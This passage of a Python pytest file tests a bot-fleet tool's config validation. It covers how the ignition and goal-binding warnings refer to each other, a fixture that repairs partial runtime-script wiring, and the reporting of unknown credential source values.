        are off, which is correct for its own manager-checkin pair (a
        defaults.jobs entry that timers being off means was never composed)
        and would be wrong here, since briefing.slots/brief.on_start are
        per-bot fields with nothing to do with system-defaults timers."""
        (fleet_dir / "fleet.yaml").write_text(
            _with_fleet_key(
                (fleet_dir / "fleet.yaml").read_text(),
                "  system_defaults:\n    enabled: false\n",
            )
        )
        report, fleet = _validate_with_real_resolver(fleet_dir, monkeypatch)
        assert not (fleet.system_defaults.enabled and fleet.system_defaults.timers), (
            "precondition: this fleet must actually have timers disabled, or "
            "the test proves nothing"
        )
        assert _ignition_warnings(report)


class TestGoalBindingAndIgnitionNameEachOther:
    """#1680 finding 2, at validate() time. Both warnings are emitted here —
    doctor renders the goal-binding one verbatim — so the clause lives with
    the text rather than being pasted on by one surface, and `validate` and
    `doctor` cannot end up telling an operator different things.

    `fleet_dir`'s lead/worker-1 team already makes `lead` a leaf manager and
    the fixture declares no projects; what varies below is only which of the
    two conditions is fixed. The repo's real claudlobby/_runtime_scripts/ is wired (the
    TestIgnitionValidation pattern) because task-recheck ships opt-out and a
    resolver-unavailable fallback reads it as ARMED, which would collapse
    every disarmed case here to silence.
    """

    def _report(self, fleet_dir, monkeypatch):
        report, _fleet = _validate_with_real_resolver(fleet_dir, monkeypatch)
        return report

    @staticmethod
    def _goal(report):
        hits = _goal_binding_warnings(report)
        assert len(hits) == 1, report.warnings
        return hits[0]

    @staticmethod
    def _ignition(report):
        hits = _ignition_warnings(report)
        assert len(hits) == 1, report.warnings
        return hits[0]

    def test_each_warning_names_the_other_when_both_conditions_hold(
        self, fleet_dir, monkeypatch
    ):
        report = self._report(fleet_dir, monkeypatch)
        assert "ignition warning beside this one" in self._goal(report)
        assert "goal-binding warning beside this one" in self._ignition(report)

    def test_the_ignition_warning_drops_the_clause_once_projects_are_declared(
        self, fleet_dir, monkeypatch
    ):
        (fleet_dir / "projects.yaml").write_text(
            "projects:\n  shop:\n    title: Shop\n    repos: [acme/storefront]\n"
        )
        report = self._report(fleet_dir, monkeypatch)
        ignition = self._ignition(report)
        assert "goal-binding warning beside this one" not in ignition, ignition
        assert not _goal_binding_warnings(report), (
            "precondition: declaring projects must silence the goal-binding "
            "warning, or this measures the wrong fleet shape"
        )

    def test_the_goal_binding_warning_drops_the_clause_once_a_door_is_armed(
        self, fleet_dir, monkeypatch
    ):
        (fleet_dir / "fleet.yaml").write_text(
            _arm_briefing((fleet_dir / "fleet.yaml").read_text())
        )
        report = self._report(fleet_dir, monkeypatch)
        goal = self._goal(report)
        assert "ignition warning beside this one" not in goal, goal
        assert not _ignition_warnings(report), (
            "precondition: an armed door must silence the ignition warning, "
            "or this measures the wrong fleet shape"
        )

    def test_the_ignition_clause_is_absent_when_no_manager_is_check_in_equipped(
        self, fleet_dir, monkeypatch
    ):
        """The one this suite originally missed, and the reason the condition
        is a named predicate rather than `not fleet.projects`.

        At validate() time the no-projects finding ALSO requires a
        check-in-equipped leaf manager. A fleet whose manager is not equipped
        has no projects and still gets NO goal-binding warning — so an
        ignition clause keyed on `not fleet.projects` alone sent the operator
        hunting for a warning that is not in the output. That is the exact
        failure the cross-reference exists to prevent, inverted.

        Doctor does not have this shape, because `check_goal_binding` carries
        its own plain no-projects line for precisely this fleet — which is why
        the doctor-level sibling of this test passed while this one was absent.
        """
        (fleet_dir / "fleet.yaml").write_text(
            _with_fleet_key(
                (fleet_dir / "fleet.yaml").read_text(),
                "  system_defaults:\n    protocols: false\n",
            )
        )
        report = self._report(fleet_dir, monkeypatch)
        assert not _goal_binding_warnings(report), (
            "precondition: no manager may be check-in-equipped here, or the "
            "test measures the equipped shape it exists to distinguish from"
        )
        ignition = self._ignition(report)
        assert "goal-binding warning beside this one" not in ignition, ignition

    def test_the_ignition_clause_is_placed_before_the_arm_line(
        self, fleet_dir, monkeypatch
    ):
        ignition = self._ignition(self._report(fleet_dir, monkeypatch))
        assert ignition.index("co-requisite") < ignition.index("Cheapest to arm:")
        assert ignition.rstrip().endswith("claudlobby host update apply"), ignition


class TestTheValidatorFixtureRefusesDeadWiring:
    """#1689 positive control for `_validate_with_real_resolver` — the twin of
    `test_doctor.py::TestTheFixtureRefusesDeadWiring`.

    This is the site that actually broke on #1588 (`fleet_dir / "lib"`), so
    the assertion guarding it is the one most worth proving fires.
    """

    def test_the_shared_fixtures_pre_made_lib_is_REPAIRED_not_skipped(
        self, fleet_dir, monkeypatch
    ):
        """Armed with the REAL shipped armer rather than a synthetic
        directory: `conftest.equip_grammar` plants a one-file `claudlobby/_runtime_scripts/` for the
        modules that need the package grammar, and its own docstring records
        that helpers linked the real tree only when `root / "lib"` did not exist
        — so a partial one made them skip, and run the test against doors it
        could not read. A module that equips the grammar and then calls
        this helper is the live pairing, and it must be repaired, not skipped.
        """
        from tests.conftest import equip_grammar

        equip_grammar(fleet_dir)
        assert (fleet_dir / "lib").exists(), "precondition: the armer ran"
        assert not (fleet_dir / "lib" / "env-tiers.sh").exists(), (
            "precondition: claudlobby/_runtime_scripts/ must be PARTIAL — that is the case an "
            "existence-keyed guard gets wrong"
        )
        report, _fleet = _validate_with_real_resolver(fleet_dir, monkeypatch)
        assert (fleet_dir / "lib" / "env-tiers.sh").is_file()
        assert _ignition_warnings(report), (
            "with the wiring live the disarm lands and the ignition warning "
            "fires — which is what the repair protects"
        )

    def test_the_assertion_FIRES_when_repair_is_impossible(
        self, fleet_dir, monkeypatch
    ):
        (fleet_dir / "lib").mkdir(exist_ok=True)
        (fleet_dir / "lib" / "env-tiers.sh").mkdir()
        with pytest.raises(AssertionError, match="does not carry the real claudlobby/_runtime_scripts/"):
            _validate_with_real_resolver(fleet_dir, monkeypatch)


class TestAnUnknownCredentialSourceIsAnError:
    """#1817: an unknown `credential_sources` value is a validation error, and
    every bot is still validated. `_validate_bots` used to bind `hint` to a
    text hint as well, so the call to the `hint` helper raised
    UnboundLocalError, or TypeError once a missing expertise had set the text."""

    LEAD = "    lead:\n      expertise: [orchestration]\n"
    WORKER = "    worker-1:\n      expertise: [software-engineering]\n"

    def _write(self, fleet_dir, *, lead_expertise="orchestration"):
        text = (fleet_dir / "fleet.yaml").read_text()
        assert self.LEAD in text and self.WORKER in text, "the fixture manifest moved"
        text = text.replace(self.LEAD, f"    lead:\n      expertise: [{lead_expertise}]\n"
                                       "      credential_sources: {PROBE_TOKEN: 'cli:typo'}\n")
        text = text.replace(self.WORKER, self.WORKER
                            + "      credential_sources: {OTHER_TOKEN: 'cli:gh-tokn'}\n")
        (fleet_dir / "fleet.yaml").write_text(text)

    @pytest.mark.parametrize("lead_expertise", ["orchestration", "no-such-area"])
    def test_each_unknown_source_is_reported_and_validation_goes_on(
        self, fleet_dir, monkeypatch, lead_expertise
    ):
        monkeypatch.setenv("GITHUB_PAT", "ghp_xxxxxxxxxxxxxxxxxxxx")
        self._write(fleet_dir, lead_expertise=lead_expertise)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        report = validate(fleet, _make_paths(fleet_dir))
        sources = [e for e in report.errors if "credential_sources" in e]
        known = "one of: cli:gh-token, literal, mint:github-app — did you mean 'cli:gh-token'?"
        assert sources == [
            f"bot 'lead': credential_sources['PROBE_TOKEN'] = 'cli:typo' is not in the closed "
            f"source registry, {known}",
            f"bot 'worker-1': credential_sources['OTHER_TOKEN'] = 'cli:gh-tokn' is not in the "
            f"closed source registry, {known}",
        ]
        missing = [e for e in report.errors if "expertise 'no-such-area'" in e]
        assert len(missing) == (lead_expertise == "no-such-area")

    def test_config_validate_exits_with_the_error_and_no_traceback(
        self, fleet_dir, monkeypatch, capsys
    ):
        from claudlobby.__main__ import main

        monkeypatch.setenv("GITHUB_PAT", "ghp_xxxxxxxxxxxxxxxxxxxx")
        self._write(fleet_dir)
        rc = main(["--root", str(fleet_dir), "--json", "config", "validate"])
        captured = capsys.readouterr()
        result = json.loads(captured.out)
        # A validation error is a conflict (exit 4); an exception would be an
        # internal error (exit 1) with a diagnostic line on stderr.
        assert rc == 4, captured
        assert result["error"]["code"] == "conflict"
        assert any("'cli:typo' is not in the closed source registry" in e
                   for e in result["data"]["errors"])
        assert "diagnostic" not in captured.err and "Traceback" not in captured.err
